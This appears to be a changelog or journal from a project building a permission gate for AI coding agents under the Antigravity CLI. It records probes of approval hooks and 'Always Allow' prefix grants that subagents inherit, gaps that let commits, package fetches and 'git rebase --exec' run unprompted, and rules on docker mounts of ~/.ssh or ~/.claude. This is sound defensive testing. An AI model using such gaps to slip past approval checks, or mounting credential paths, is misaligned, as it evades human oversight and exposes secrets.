Changed: updated scripts/spikes/probe-agy-grants.sh with a workspace PreToolUse logger (pre-hook.py returning {"decision": "allow"} in logger mode and auto_approve in approver mode, recording conversationId/tool/command to pre.log), added control b0 (proving workspace auto_approve executes echo probe-b0 in print mode), passed --settings permissions.allow for command(git push origin main) on a3 and c2 so only cobot's force_ask separates the push from running, and added denied_by_hook() guards; updated docs/reference/antigravity-mechanics.md, docs/harnesses.md (Antigravity CLI 1.5.20 Gate in a subagent -> ok from conclusive c2-default), and .agent/CONTEXT.md from the live signed-in agy 1.5.20 run (cobot-probe-agy-87997).
Why: without controls b0, push_allow on a3/c2, and a PreToolUse log, print mode's default refusal of unapproved commands made b1 and c2 ambiguous; live run 87997 proved force_ask beats both active workspace auto_approve (b0+b1) and --settings allow in both main thread (a3) and builder subagent (c2-default, child conversationId logged in pre.log, denied_actions, no PostToolUse), and run 83619 revealed that returning {} without "decision" from PreToolUse denies the call on agy 1.5.20.
Proof: live signed-in agy 1.5.20 run cobot-probe-agy-87997 (a1/a3/b0/b1/c1-default/c2-default ok, a2 info PostToolUse on exit 1 with error:"", auto mode unavailable); ruff 0.17.6 check & format clean (559 files); shellcheck clean; check-plugin.py ok (35 skills, 626 agent tokens); sync-agents.py --check in sync; markdownlint-cli2 0.24.2 0 issues (174 files); cobot-memory check ok (brief 6000/6000); pytest test_check_plugin, test_cobot_session, test_gate_agy, test_agents_sync, test_workflow_skills 368 passed.
Open: a4 manual TUI prompt-rejection check, --mode auto (unavailable on tested account), and full smoke-agy.sh on 1.5.20 remain unrun; branch ready for owner review/push.
verified: tree e78e3e58a6b13d11daba9a705bee78b828bf9817 · ruff 0.17.6, shellcheck, check-plugin, sync-agents, markdownlint 0.24.2, cobot-memory check, pytest (368 passed), live agy 1.5.20 probe-agy-grants.sh (87997)

## 2026-11-30 — narrow agy session-cacheable ask to repo-local runners and git rebase/init
Changed: tightened AGY_SESSION_ASK_PATTERNS (git rebase/init only — git commit* moved to force_ask), AGY_DEV_OPAQUE_HEADS (make/gmake/just/task only), and AGY_DEV_OPAQUE_SUBCOMMANDS (removed pnpm/yarn dlx and bun x) in plugins/cobot/bin/cobot-rules so git commit, external-code runners (npx, uvx, bunx, pnpm/yarn dlx, bun x), package additions, and docker/podman run emit force_ask under agy; updated tests/test_gate_agy.py (13 ask + 25 force_ask cases + force_ask offer check) and tests/test_cobot_rules.py (sync --runtime agy excludes command(git commit)) via TDD; updated scripts/spikes/smoke-agy.sh d1 mode check; recorded the live interactive agy 1.5.20 Always-Allow measurement (exact choice 2/3 wording, prefix matching, and subagent cache inheritance) in docs/reference/antigravity-mechanics.md and docs/harnesses.md; updated README.md, docs/configuration.md, docs/01-decisions.md (decision 39 point 4), docs/adr/0009-host-agnostic-core-and-agy-modes.md (2026-11-30 amendment), and CHANGELOG.md.
Why: live interactive probing on agy 1.5.20 in default mode proved Always Allow choice 2 ("commands that start with '<prefix>'") generalizes by prefix (git commit --allow-empty -m a auto-approved -m b), is inherited by subagents (a self subagent ran git commit --allow-empty -m c without prompting), and clears on a new session (while choice 3 offers Persist to settings.json); therefore git commit (the enforced barrier keeping builders from committing), external-code runners, package additions, and docker/podman run must all use force_ask.
Proof: ruff 0.17.6 check & format clean (559 files); shellcheck clean; check-plugin.py ok (35 skills, 626 agent tokens); sync-agents.py --check in sync; markdownlint-cli2 0.24.2 0 issues (175 files); cobot-memory check ok; pytest test_gate_agy, test_check_plugin, test_cobot_session, test_agents_sync, test_workflow_skills, test_cobot_rules::test_sync_runtimeAgy_rendersAgyPermissionsWithoutWriting 396 passed; live interactive agy 1.5.20 Always-Allow measurement including self subagent check (2026-11-30).
Open: branch ready for owner review/push; docker run -v ~/.ssh:/k vs -v $HOME:/h rule-reason discrepancy reported separately (both now emit force_ask under agy).
verified: tree 0bca1c66deee32de85122d4eb85d7c4cdb5298df · ruff 0.17.6, shellcheck, check-plugin, sync-agents, markdownlint 0.24.2, cobot-memory check, pytest (396 passed), live agy 1.5.20 Always-Allow probe

## 2026-12-02 — close the gate gaps on plain commands and hold agent-scoped asks
Changed: plugins/cobot/bin/cobot-rules (lifts(): an agent-scoped ask is lifted only by an agent-scoped allow, with the hint "an owner allow matches but lacks @<scope>"; uv run with a package option adds its prefix as an opaque segment while the inner command keeps its rows; mount_hit() judges each docker/podman run -v/--mount host side with the protected-path check; git --attr-source/--config-env read as value options; OFFERED_ROWS keeps git commit only); plugins/cobot/bin/_cobot_reverse.py (mount_sources, host_path, a folder above home and ${HOME} are wide mounts, DEVICE_NOTE reworded); plugins/cobot/policy/default.rules (uv pip install, go install <module>@<version>, git revert/cherry-pick/am ask; git rebase --exec/-x prompt only); new tests/test_gate_gaps.py and rows in test_cobot_rules, test_gate_agy, test_ops_corpus; CHANGELOG.md, docs/01-decisions.md (decision 44, decision 31 amended), docs/02-design.md, docs/configuration.md, docs/development.md, skills rules and onboard.
Why: measured gaps on plain forms (ADR-0010): an unscoped owner allow opened any command to the read-only agents; uv run --with fetched packages silently where uvx asks; commits made by revert/cherry-pick/am were silent for builders; an owner allow on docker run silenced -v ~/.claude; git rebase --exec ran under the offered allow line.
Proof: challenger pass on the design before code, security-reviewer pass on the diff (ten findings, eight fixed, two recorded in decision 44); XDG_CONFIG_HOME=$HOME/.config uv run pytest --cov=plugins/cobot/bin --cov-fail-under=85 exit 0, 0 failed, coverage 98.32%; ruff 0.17.6 check and format clean; shellcheck clean; markdownlint-cli2 0.24.2 0 issues; check-plugin.py ok; sync-agents.py --check in sync; claude plugin validate --strict (plugin and marketplace) ok; zizmor medium clean.
Open: not run live under agy (tests only); docker compose run -v <protected> <command> is not read; go install with an @ inside -ldflags asks; the repository's own test command asks until the owner adds the allow line from docs/development.md; .agent/JOURNAL.md is over 400 lines (cobot-memory compact).
Next: ESPHome expert, then release 0.5.0.
verified: tree 76a7c8e439bde56cee9c73fb6295286410d8d1df · pytest full suite with coverage (98.32%), ruff 0.17.6, shellcheck, markdownlint 0.24.2, check-plugin, sync-agents, claude plugin validate --strict, zizmor
